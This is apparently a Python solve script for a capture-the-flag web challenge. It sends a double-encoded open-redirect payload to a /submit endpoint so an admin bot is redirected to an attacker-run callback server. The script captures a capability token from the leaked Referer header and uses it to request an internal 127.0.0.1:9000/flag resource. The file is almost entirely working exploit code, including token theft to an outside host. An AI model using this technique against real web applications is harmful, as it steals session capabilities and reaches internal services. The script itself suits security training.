#!/usr/bin/env python3
import argparse
import base64
import json
import re
import threading
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

leaked = {"cap": None, "referer": None}
event = threading.Event()

def b64u_decode(s: str) -> bytes:
    s += "=" * ((4 - len(s) % 4) % 4)
    return base64.urlsafe_b64decode(s.encode())

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        ref = self.headers.get("Referer", "")
        print("[+] callback hit")
        print("[+] Referer:", ref)

        qs = urllib.parse.parse_qs(urllib.parse.urlparse(ref).query)
        cap = qs.get("cap", [None])[0]
        if cap:
            leaked["cap"] = cap
            leaked["referer"] = ref
            event.set()

        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"ok\n")

    def log_message(self, fmt, *args):
        return

def post_submit(base_url: str, callback_host: str):
    # Double-encoded %09:
    #   /%2509/host  -> CookieAuth sees /%09/host as local
    #   bot removes %09 -> //host -> cross-origin redirect
    payload = f"/logout?ReturnUrl=/%2509/{callback_host}/leak"
    print("[+] submit payload:", payload)

    req = urllib.request.Request(
        base_url.rstrip("/") + "/submit",
        data=payload.encode(),
        method="POST",
        headers={"Content-Type": "text/plain"},
    )
    with urllib.request.urlopen(req, timeout=10) as r:
        print("[+] /submit:", r.status, r.read().decode(errors="replace"))

def fetch_flag(base_url: str, cap: str):
    obj = json.loads(b64u_decode(cap))
    print("[+] decoded cap:", obj)

    resource_path = obj["r"]
    target = "http://127.0.0.1:9000/flag"

    url = (
        base_url.rstrip("/")
        + resource_path
        + "?"
        + urllib.parse.urlencode({"target": target, "cap": cap})
    )

    print("[+] flag URL:", url)
    with urllib.request.urlopen(url, timeout=10) as r:
        body = r.read().decode(errors="replace")
        print("[+] response:")
        print(body)

        m = re.search(r"NHNC\{[^}]+\}", body)
        if m:
            print("[+] FLAG =", m.group(0))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True, help="challenge base URL, e.g. http://host:5000")
    ap.add_argument("--listen-host", default="0.0.0.0")
    ap.add_argument("--listen-port", type=int, default=8080)
    ap.add_argument("--callback-host", required=True, help="public HTTP host:port/path host only, e.g. x.x.x.x:8080 or abc.ngrok-free.app")
    args = ap.parse_args()

    srv = HTTPServer((args.listen_host, args.listen_port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print(f"[+] listening on {args.listen_host}:{args.listen_port}")

    post_submit(args.base, args.callback_host)

    print("[*] waiting for admin bot callback...")
    if not event.wait(30):
        print("[-] no callback. Check that callback host is reachable over plain HTTP.")
        return

    fetch_flag(args.base, leaked["cap"])

if __name__ == "__main__":
    main()